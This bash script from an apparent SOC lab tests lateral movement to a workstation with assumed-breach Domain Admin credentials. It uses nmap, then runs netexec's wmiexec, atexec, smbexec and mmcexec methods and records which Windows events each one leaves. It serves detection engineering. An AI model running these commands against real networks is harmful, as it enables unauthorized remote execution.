#!/bin/bash
# Phase 4 step 9 — lateral movement KALI01 -> WS01 with the (assumed-breach) Domain Admin
#   T1021.002 SMB/Admin Shares, T1047 WMI, T1053.005 Scheduled Task (atexec), T1569.002 Service (smbexec)
# Each method runs `whoami` with a timeout: the point is to see which works and what each one
# leaves in the logs (Security 4624/4672, 7045, 4698, Sysmon 1, Defender).
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/09-lateral-ws01.sh
set -u
cd /home/kali
P=$(cat .da-assumed); T=10.10.10.21
echo "== start $(date -u +%FT%TZ)"
echo "== ports on WS01"
nmap -Pn -p 135,139,445,3389,5985 $T 2>/dev/null | grep -E "^[0-9]+/tcp"
echo "== SMB auth (Pwn3d! = local admin)"
timeout 60 netexec smb $T -u it.helpdesk -p "$P" </dev/null 2>/dev/null | grep -E '\[\+\]|\[-\]' | sed -E 's/:[^ ]+/:******/'
for m in wmiexec atexec smbexec mmcexec; do
  echo "== exec method: $m  ($(date -u +%T))"
  timeout 90 netexec smb $T -u it.helpdesk -p "$P" --exec-method $m -x 'whoami /user & hostname' </dev/null 2>/dev/null \
    | grep -vE '^\s*$' | grep -vE '\[\+\] soclab' | sed -E 's/^SMB +[0-9.]+ +445 +WS01 +//' | head -4
  [ ${PIPESTATUS[0]} -eq 124 ] && echo "   (timed out)"
done
echo "== end $(date -u +%FT%TZ)"
